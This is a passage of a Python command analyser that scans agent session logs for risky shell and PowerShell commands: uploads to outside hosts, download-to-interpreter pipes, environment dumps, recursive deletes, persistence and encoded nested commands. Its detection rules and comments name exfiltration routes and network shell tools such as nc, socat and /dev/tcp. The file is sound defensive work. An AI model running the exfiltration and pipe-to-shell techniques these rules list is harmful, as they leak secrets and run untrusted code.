                dropped.add(k)
                written.extend((t, here.text) for t in targets)
                continue
            runner = next((r for r in readers if r in _POWERSHELL or r in ("iex", "invoke-expression", "cmd")), "")
            shell = "powershell" if runner in _POWERSHELL or runner.startswith("i") else "cmd" if runner == "cmd" else (
                "powershell" if windows and runner else "bash")
            if any(r in _CODE_RUNNERS for r in readers):
                code.append(here.text)
                if windows:
                    continue                            # code in a here-string: read as code only
            scripts.append((here.text, shell))
    del words
    return scripts, code, _MARK.sub(lambda m: "" if int(m.group(1)) in dropped else
                                    heres[int(m.group(1))].text if int(m.group(1)) < len(heres) else "", lifted), written


def _substitutions(text: str) -> list[str]:
    return _substituted(text) + _BACKTICKS.findall(text)


def _substituted(text: str) -> list[str]:
    """The text of each outermost $(...), <(...) and >(...), however deep the brackets inside it go.

    One pass with a stack. A pattern for balanced brackets has to stop at some depth: exec(sys.stdin.read()) inside
    $(...) is two levels, and a pattern that allowed one did not see the substitution at all.
    """
    out, stack, i = [], [], 0              # stack: "(" , "$(" with where it opened, or a quote
    while True:
        m = _OPENERS.search(text, i)
        if not m:
            return out
        i, c = m.start(), m.group(0)
        top = stack[-1][0] if stack else ""
        if top == "'":
            j = text.find("'", i + 1) if c != "'" else i
            if j < 0:
                return out
            stack.pop()
            i = j + 1
            continue
        if c == "\\":
            i += 2
            continue
        if c in "'\"":
            if top == c:
                stack.pop()
            elif not (c == "'" and top == '"'):
                stack.append((c, i))
            i += 1
            continue
        if top == '"' and c not in ("$(", ")"):
            i += 1
            continue
        if len(c) == 2:
            stack.append(("$(", i + 2))
            i += 2
            continue
        if c == "(":
            stack.append(("(", i))
        elif stack and top in ("(", "$("):
            kind, start = stack.pop()
            if kind == "$(" and not any(k == "$(" for k, _ in stack):
                out.append(text[start:i])
        i += 1


# The command

def analyse(command: str, shell: str = "", remotes: dict[str, str] | None = None, _depth: int = 0) -> CommandFacts:
    """What one command does, as far as its text shows. This does not raise.

    `shell` is the shell the agent ran it in when the log says so ("bash", "powershell", "cmd"). Without it, a
    command that looks like PowerShell or cmd is read both as that and as POSIX shell, and what either finds counts:
    a POSIX shell takes c\\url for curl, and PowerShell does not. `remotes` are git remotes that earlier commands of
    the session added: name -> host.
    A command that could not be read comes back with `unread` set, and with whatever was found before that.
    """
    facts = CommandFacts()
    shell = shell.lower().removesuffix(".exe")
    if shell in _POWERSHELL or shell == "cmd":
        readings = [True]
    elif shell in _POSIX_SHELLS or not _looks_windows(command):
        readings = [False]
    else:
        readings = [False, True]
    for windows in readings:
        found = CommandFacts()
        try:
            _read(found, command, shell, windows, remotes, _depth)
        except Exception:       # a command is log text: no shape of it may stop a scan or a report
            found.unread = True
        _merge(facts, found)
    return facts


def _read(facts: CommandFacts, command: str, shell: str, windows: bool, remotes: dict[str, str] | None,
          _depth: int) -> None:
    known_remotes = dict(remotes or {})
    # A here-document is not more commands. It is taken out before the command is split into words, and what it
    # is given to decides how it is read: commands for a shell, code for an interpreter, or text.
    lifted, heres = (_lift_powershell if windows else _lift_posix)(command.replace("\x00", " "))
    parts = _split(_windows_words(lifted) if windows else _posix_words(lifted.replace("\n", " ; ")))
    nested, code, command, written = _documents(parts, heres, lifted, windows)  # `command`: the text the rules read
    facts.texts.extend(written)
    for text in code:                                           # open('.env') in code names a file as cat .env does
        facts.tokens.extend(_QUOTED.findall(text))
    facts.pipe_to_shell = any(rx.search(command) for rx in _PIPE_TO_SHELL) or _runs_its_input(parts)
    for rx, label in _DESTRUCTIVE:
        if rx.search(command) and label not in facts.destructive:
            facts.destructive.append(label)
    seen_hosts = set(facts.hosts)
    for u in URL.findall(command):
        h = host_of(u)
        if h and h not in seen_hosts:
            seen_hosts.add(h)
            facts.hosts.append(h)
    if _ENV_DUMP.search(command):
        facts.dumps_env = True

    interpreter = False
    for seg, piped in parts:
        seg = [w for w in (_MARK.sub("", w) for w in seg) if w]
        if not seg:
            continue
        prog, args = _program(seg)
        first = _name(seg[0])
        if first in ("env", "printenv") and not [w for w in seg[1:] if not w.startswith("-")]:
            facts.dumps_env = True
            facts.programs.append(first)
        if not prog:
            continue
        facts.programs.append(prog)
        facts.tokens.extend(seg)
        low = [a.lower() for a in args]
        plain = [a for a in args if not a.startswith("-")]
        for i, w in enumerate(seg):
            if w in (">", ">>", ">|") and i + 1 < len(seg):
                facts.written.append(seg[i + 1])
        redirected_in = "<" in seg or "<<<" in seg

        # Writes, and what makes a change outlive the session
        if prog in ("tee", "cp", "mv", "ln", "install") and args and (not windows or prog in ("ln", "install")):
            facts.written.extend(a for a in (args if prog == "tee" else args[-1:]) if not a.startswith("-"))
        if prog == "sed" and any(a.startswith("-i") for a in args):
            facts.written.extend(a for a in args[-1:])
        if prog == "crontab" and "-l" not in args:
            facts.written.append("crontab")
        service = prog == "sc" and low[:1] and low[0] in ("create", "config", "start", "stop", "delete", "query")
        if prog in ("set-content", "add-content", "out-file", "tee-object", "new-item", "ni", "ac") or (
                windows and prog in ("sc", "tee") and not service):     # sc is Set-Content, or the service tool
            target = _value(args, "path", "filepath", "literalpath") or next(iter(_positional(args)), "")
            if target:
                facts.written.append(target)
        if prog in ("copy-item", "cpi", "copy", "move-item", "mi", "move", "xcopy", "robocopy") or (
                windows and prog in ("cp", "mv")):
            target = _value(args, "destination") or (_positional(args)[-1:] or [""])[0]
            if target:
                facts.written.append(target)
        if prog in ("new-itemproperty", "set-itemproperty", "sp"):
            facts.written.append(_value(args, "path", "literalpath") or next(iter(_positional(args)), ""))
        if prog == "reg" and low[:1] == ["add"] and len(args) > 1:
            facts.written.append(args[1])
        if (prog == "schtasks" and "/create" in low) or prog in ("register-scheduledtask", "new-scheduledtask"):
            facts.written.append("schtasks")
        if (prog == "sc" and low[:1] == ["create"]) or prog == "new-service":
            facts.written.append("windows-service")
        if prog == "git" and "config" in low[:4]:
            setting = [a for a in args[low.index("config") + 1:] if not a.startswith("-")]
            builtin = len(setting) >= 2 and setting[0].lower().endswith(".helper") and (
                not setting[1].strip() or setting[1].split()[0] in _HELPERS)       # also "" to switch the helper off
            if len(setting) >= 2 and _GIT_RUNS.match(setting[0]) and not builtin:
                facts.written.append(".git/config")
                m = re.match(r"(?i)^remote\.([^.]+)\.(?:push)?url$", setting[0])
                host = host_of(setting[1]) or (_REMOTE.match(setting[1]).group(1) if _REMOTE.match(setting[1]) else "")
                if m and host:
                    facts.remotes[m.group(1)] = host
        if prog == "git" and low[:1] == ["remote"] and len(plain) >= 4 and plain[1] in ("add", "set-url"):
            host = host_of(plain[3]) or (_REMOTE.match(plain[3]).group(1) if _REMOTE.match(plain[3]) else "")
            if host:
                facts.remotes[plain[2]] = host

        # The whole environment
        if prog == "printenv" and not args or prog == "export" and args == ["-p"] or prog == "set" and not args:
            facts.dumps_env = True
        if prog in ("get-childitem", "gci", "dir", "ls", "get-item", "gi") and any(
                re.fullmatch(r"env:[\\/]?\*?", a, re.IGNORECASE) for a in args):
            facts.dumps_env = True

        # Deletes
        if prog in _DELETERS:
            recursive = (any(re.match(r"^-\w*[rR]", a) or a == "--recursive" for a in args) if prog == "rm" and not windows
                         else _flag(args, "recurse", 1) or "/s" in low
                         or any(re.fullmatch(r"-[rfv]+", a) and "r" in a for a in low) or "--recursive" in low)
            if recursive:
                targets = [a for a in plain if not (re.fullmatch(r"/[a-zA-Z]", a) and prog != "rm")]    # not /s, /q
                targets.append(_value(args, "path", "literalpath"))
                broad = [t for t in targets if t and _RM_BROAD.match(t)]
                facts.destructive.append("recursive delete of " + broad[0] if broad else "recursive delete")

        # Commands inside this command
        if prog in _POSIX_SHELLS and not windows:
            at = next((i for i, a in enumerate(args) if re.fullmatch(r"-[a-z]*c", a)), None)
            if at is not None and at + 1 < len(args):
                nested.append((args[at + 1], prog))
        elif prog in _POSIX_SHELLS:
            at = next((i for i, a in enumerate(low) if re.fullmatch(r"-[a-z]*c", a)), None)
            if at is not None and at + 1 < len(args):
                nested.append((" ".join(args[at + 1:]), "bash"))
        if prog in _POWERSHELL:
            for i, a in enumerate(low):
                if (a in ("-e", "-ec") or a.startswith("-en")) and i + 1 < len(args):
                    nested.append((_decode(args[i + 1], "utf-16-le"), "powershell"))
                    break
                if a in ("-c", "-command") or (a.startswith("-co") and "command".startswith(a[1:])):
                    nested.append((" ".join(args[i + 1:]), "powershell"))
                    break
            else:
                script = [a for i, a in enumerate(args) if not a.startswith("-") and not a.lower().endswith(".ps1")
                          and not (i and low[i - 1].startswith(_POWERSHELL_VALUES))]
                if script and not any(a in ("-f", "-file") for a in low):
                    nested.append((" ".join(script), "powershell"))
        if prog == "cmd":
            at = next((i for i, a in enumerate(low) if a in ("/c", "/k")), None)
            if at is not None and at + 1 < len(args):
                nested.append((" ".join(args[at + 1:]), "cmd"))
        if prog == "eval" and args:
            nested.append((" ".join(args), shell))
        if prog in _CODE_RUNNERS:
            facts.tokens.extend(q for a in args for q in _QUOTED.findall(a))   # python3 -c "open('.env')"
        # Code on standard input: python3 - <<'PY' ... PY
        interpreter = interpreter or (prog in _CODE_RUNNERS and ("-" in args or "<<" in seg or piped))

        # Sends
        seg_hosts = [h for h in (host_of(u) for w in seg for u in URL.findall(w)) if h]
        web = prog in ("invoke-webrequest", "iwr", "invoke-restmethod", "irm")
        if prog in ("curl", "wget") or web:  # a URL given without its scheme
            for i, a in enumerate(args):
                m = re.match(r"^((?:localhost|[\w-]+(?:\.[\w-]+)+)(?::\d+)?)(?:/|$)", a)
                if m and "=" not in a and not a.startswith(("-", "@", ".")) and "." in m.group(1) + ".":
                    name = m.group(1).split(":")[0]
                    # notes.md is a file, but transfer.sh/notes.md is a host and a path on it
                    a_file = ("/" not in a and name.rsplit(".", 1)[-1].lower() in _FILE_ENDINGS) or (
                        i and _NOT_THE_URL.match(args[i - 1]))
                    if re.search(r"(^localhost|:\d+$|\.[a-z]{2,}$)", m.group(1), re.IGNORECASE) and not a_file:
                        seg_hosts.append(name)
        why = ""
        # In Windows PowerShell curl and wget are other names for Invoke-WebRequest, and take its parameters.
        if web or (prog in ("curl", "wget") and any(a.startswith(("-uri", "-method", "-body", "-infile", "-usebasic"))
                                                    for a in low)):
            method = _value(args, "method").upper()
            if method in ("POST", "PUT", "PATCH", "DELETE") or "-form" in low or any(
                    _flag(args, n, 2) for n in ("body", "infile")):
                why = f"PowerShell web request ({method or 'with a body'})"
        elif prog == "curl":
            method = next((args[i + 1].upper() for i, a in enumerate(args[:-1]) if a in ("-X", "--request")), "")
            if any(_CURL_UPLOAD.match(a) or re.match(r"^-[a-zA-Z]*[dFT]$", a) for a in args):
                why = "curl upload"
            elif method in ("POST", "PUT", "PATCH") or any(re.match(r"^-X(POST|PUT|PATCH)$", a) for a in args):
                why = f"curl {method or 'POST'}"
        elif prog == "wget" and any(a.startswith(("--post-data", "--post-file", "--body-")) for a in args):
            why = "wget post"
        elif prog in ("http", "https", "xh") and any(a.upper() in ("POST", "PUT", "PATCH") or "=" in a or "@" in a
                                                     for a in args):
            why = "HTTP post"
        elif prog in ("nc", "ncat", "netcat", "socat", "telnet", "ftp", "sftp"):
            if plain and not (prog in ("nc", "ncat", "netcat") and any(re.match(r"^-\w*l", a) for a in args)):
                why = f"{prog} connection"
                seg_hosts.append(plain[0].split(":")[0] if prog != "socat" else plain[-1].split(":")[1] if ":" in plain[-1] else plain[-1])
        elif prog in ("scp", "rsync", "pscp"):
            remote = [_REMOTE.match(a) for a in plain]
            if plain and remote[-1]:
                why = f"{prog} to a remote host"
            seg_hosts.extend(m.group(1) for m in remote if m)
        elif prog in ("ssh", "plink"):
            if plain:
                seg_hosts.append(plain[0].split("@")[-1])
                if piped or redirected_in:
                    why = f"data piped into {prog}"
        elif prog == "openssl" and low[:1] == ["s_client"]:
            target = next((args[i + 1] for i, a in enumerate(low[:-1]) if a == "-connect"), "")
            if target:
                why = "openssl connection"
                seg_hosts.append(target.rsplit(":", 1)[0])
        elif prog == "git" and low[:1] == ["push"]:
            named = next((a for a in plain[1:] if a in known_remotes or a in facts.remotes), "")
            if seg_hosts or any(_REMOTE.match(a) for a in args):
                why = "git push to a URL"
                seg_hosts.extend(m.group(1) for m in map(_REMOTE.match, args) if m)
            elif named:
                why = "git push to a remote added in this session"
                seg_hosts.append(facts.remotes.get(named) or known_remotes[named])
        elif prog == "aws" and args[:1] == ["s3"] and len(args) > 2 and args[-1].startswith("s3://"):
            why = "upload to S3"
            seg_hosts.append(args[-1].split("/")[2] + ".s3")
        elif prog in ("gsutil", "gcloud") and plain and plain[-1].startswith("gs://") and {"cp", "mv", "rsync"} & set(low):
            why = "upload to Google Cloud Storage"
            seg_hosts.append(plain[-1].split("/")[2] + ".gs")
        elif prog == "az" and low[:2] == ["storage", "blob"] and "upload" in " ".join(low[2:4]):
            why = "upload to Azure Storage"
        elif prog == "rclone" and low[:1] and low[0] in ("copy", "copyto", "sync", "move", "moveto") and len(plain) > 2 \
                and re.match(r"^[\w.-]{2,}:", plain[-1]):
            why = "rclone to a remote"
        elif prog in ("mail", "mailx", "sendmail", "msmtp", "mutt"):
            why = "email"
        elif prog == "gh" and args[:2] == ["gist", "create"]:
            why = "gist upload"
            seg_hosts.append("gist.github.com")
        elif prog == "start-bitstransfer" and _value(args, "transfertype").lower() == "upload":
            why = "BITS upload"
        elif prog == "bitsadmin" and "/upload" in low:
            why = "BITS upload"
        elif prog in _CODE_RUNNERS and _sends_in_code(" ".join(args)):
            why = f"network code run through {prog}"
        for h in seg_hosts:
            h = h.lower()
            if h and h not in seen_hosts:
                seen_hosts.add(h)
                facts.hosts.append(h)
        if why and not (seg_hosts and all(is_local(h) for h in seg_hosts)):
            facts.sends.append(why)
            facts.send_hosts.extend(h.lower() for h in seg_hosts if h.lower() not in facts.send_hosts and not is_local(h))

    # Sends that are not one program with arguments
    remote_hosts = [h for h in [*facts.hosts, *sorted(ips_in(command))] if not is_local(h)]
    for rx, why in _DOTNET_SENDS:
        if rx.search(command) and why not in facts.sends:
            facts.sends.append(why)
            facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    if interpreter and not facts.sends and _sends_in_code(command):
        facts.sends.append("network code given to an interpreter")       # a script on standard input, for one
        facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    if not facts.sends and _url_carries(command):
        facts.sends.append("data put into the address of a request")
        facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    m = _DNS_CARRIER.search(command)
    if m:
        facts.sends.append("a DNS lookup of a name put together from data")
        facts.hosts.extend(h for h in [m.group(1).lower()] if h not in facts.hosts)
        facts.send_hosts.extend(h for h in [m.group(1).lower()] if h not in facts.send_hosts)
    if not facts.sends and re.search(r"/dev/(tcp|udp)/", command):
        facts.sends.append("raw socket through /dev/tcp")

    # Open up what the command wraps, and read it the same way
    if _depth < _MAX_NESTING:
        nested.extend((inner, shell) for inner in _substituted(command))
        if not windows:
            nested.extend((inner, shell) for inner in _BACKTICKS.findall(command))
            nested.extend((_decode(b64, "utf-8"), "bash") for b64 in _BASE64_TO_SHELL.findall(command))
        # Every one is read: a limit on their number would let harmless ones hide the next. Each text is read once.
        for text, inner_shell in dict.fromkeys((t, s) for t, s in nested if t.strip() and t != command):
            _merge(facts, analyse(text, inner_shell, {**known_remotes, **facts.remotes}, _depth + 1))


def _runs_its_input(parts: list[tuple[list[str], bool]]) -> bool:
    """A download piped into python, node, perl, ruby or php that runs what it is given.

    An interpreter runs its standard input when it is given no code of its own: `| python3`, `| python3 -`,
    `| python3 -E`, `| python3 /dev/stdin`, `| node --input-type=module`. Given code of its own it reads the download
    as data, which is how JSON is picked apart on many command lines, unless that code runs what it reads:
    `| python3 -c "exec(sys.stdin.read())"`. Read from the words, so padding cannot push the pipe out of reach.
    """
    for k, (seg, piped) in enumerate(parts):
        if not piped:
            continue
        prog, args = _program([w for w in (_MARK.sub("", w) for w in seg) if w])
        if not _reads_code_from_input(prog, args):
            continue
        j = k
        while j > 0 and parts[j][1]:                    # up the pipe, to what feeds it
            j -= 1
            up, up_args = _program([w for w in (_MARK.sub("", w) for w in parts[j][0]) if w])
            if up in ("curl", "wget", "iwr", "irm", "invoke-webrequest", "invoke-restmethod") or (
                    up == "base64" and any(a in ("-d", "-D", "--decode") for a in up_args)):
                return True
    return False


def _reads_code_from_input(prog: str, args: list[str]) -> bool:
    kind = "python" if re.fullmatch(r"(?:python|pypy)[0-9.]*|py", prog) else prog
    if kind not in _OWN_CODE:
        return False
    code_letters, value_letters, long_options = _OWN_CODE[kind]
    i = 0
    while i < len(args):
        a = args[i]
        if a in ("-", "/dev/stdin", "/dev/fd/0"):
            return True                                 # code from standard input; what follows is for that code
        if a == "--":
            return i + 1 >= len(args) or args[i + 1] in ("-", "/dev/stdin")
        if not a.startswith("-") or a == "-":
            return False                                # a script of its own
        if a.startswith("--"):
            name = a.split("=", 1)[0]
            if name in ("--eval", "--print"):
                return _runs_what_it_reads(kind, a.split("=", 1)[1] if "=" in a else (args[i + 1] if i + 1 < len(args) else ""))
            i += 2 if name in long_options and "=" not in a else 1
            continue
        for n, letter in enumerate(a[1:], 1):           # single letters may come together: -Ec, -ne, -rjson
            if letter in code_letters:
                code = a[n + 1:] or (args[i + 1] if i + 1 < len(args) else "")
                return letter != "m" and letter != "f" and _runs_what_it_reads(kind, code)
            if letter in value_letters:
                i += 0 if a[n + 1:] else 1              # the value is the rest of this word, or the next word
                break
        i += 1
    return True                                         # options only: the code is what comes in


def _runs_what_it_reads(kind: str, code: str) -> bool:
    return bool(_RUNS_INPUT.search(code)) or (kind in ("perl", "ruby", "php") and "`" in code)


def _sends_in_code(code: str) -> bool:
    """Code given to python, node and the like that sends something, as far as its text shows.

    A sending method, a body or a socket is a send. So is anything main took for network code, unless every call in
    it that reaches the network only fetches: urlopen(url), Request(url), conn.request("GET", path), fetch(url) or
    fetch(url, {...}) with no body. urlopen(Request(url, data)), r = Request(url, d), conn.request(m, "/", body) and
    fetch(url, opts) can send, and count.
    """
    if _INLINE_NET.search(code):
        return True
    if not _NETWORK_WORDS.search(code):
        return False
    if _NETWORK_WORDS.search(_FETCH_WORDS.sub(" ", code)):
        return True                                     # main's words beyond the ones a fetch uses: a socket, smtplib
    if _RUNS_INPUT.search(code):
        return True                                     # it runs what it fetched, which can send anything
    for m in _CALLS.finditer(code):
        args = _arguments(code, m.end())
        if args is None:
            return True                                 # not closed where it could be read: it may send
        positional = [a for a in args if not re.match(r"^\w+\s*=", a)]
        keywords = {a.split("=", 1)[0].strip() for a in args if re.match(r"^\w+\s*=", a)}
        name = m.group(1)
        if name in ("urlopen", "Request") and (len(positional) > 1 or "data" in keywords):
            return True
        if name == "request" and (len(positional) > 2 or "body" in keywords or (positional and not _READ_ONLY.match(positional[0]))):
            return True
        if name == "fetch" and len(args) > 1 and not (args[1].startswith("{") and not _SENDING_OPTIONS.search(args[1])):
            return True
    return False


def _arguments(code: str, at: int) -> list[str] | None:
    """The arguments of the call whose "(" ends at `at`, split at the commas outside brackets and quotes.

    None when the call is not closed within 2,000 characters.
    """
    depth, quote, start, out, i, end = 0, "", at, [], at, min(len(code), at + 2000)
    while i < end:
        c = code[i]
        if quote:
            if c == "\\":
                i += 1
            elif c == quote:
                quote = ""
        elif c in "'\"`":
            quote = c
        elif c in "([{":
            depth += 1
        elif c in ")]}":
            if depth == 0:
                out.append(code[start:i])
                return [a.strip() for a in out if a.strip()]
            depth -= 1
        elif c == "," and depth == 0:
            out.append(code[start:i])
            start = i + 1
        i += 1
    return None


def _url_carries(command: str) -> bool:
    """A URL after curl, wget or a web cmdlet, in the same simple command, with $(...) or a backtick right after it.

    Each run of URL characters is looked at once: "http://http://..." is one run, not one try for each "http".
    """
    done = -1
    for m in _FETCHER.finditer(command):
        if m.start() < done:
            continue
        stop = _STOPS.search(command, m.end())
        end = stop.start() if stop else len(command)
        done = end + 1
        for url in _URL_RUN.finditer(command, m.end(), end):
            after = command[url.end():url.end() + 3]
            if after.startswith(("$(", "`")) or (after[:1] in "'\"" and after[1:].startswith(("$(", "`"))):
                return True
    return False


def _merge(facts: CommandFacts, inner: CommandFacts) -> None:
    facts.unread = facts.unread or inner.unread
    facts.pipe_to_shell = facts.pipe_to_shell or inner.pipe_to_shell
    facts.dumps_env = facts.dumps_env or inner.dumps_env
    facts.remotes.update(inner.remotes)
    facts.texts.extend(inner.texts)
    for name in ("programs", "hosts", "sends", "send_hosts", "destructive", "tokens", "written"):
        mine = getattr(facts, name)
        have = set(mine)                    # a set: a command of 40,000 words is merged in one pass, not in 40,000
        for x in getattr(inner, name):
            if x not in have:
                have.add(x)
                mine.append(x)
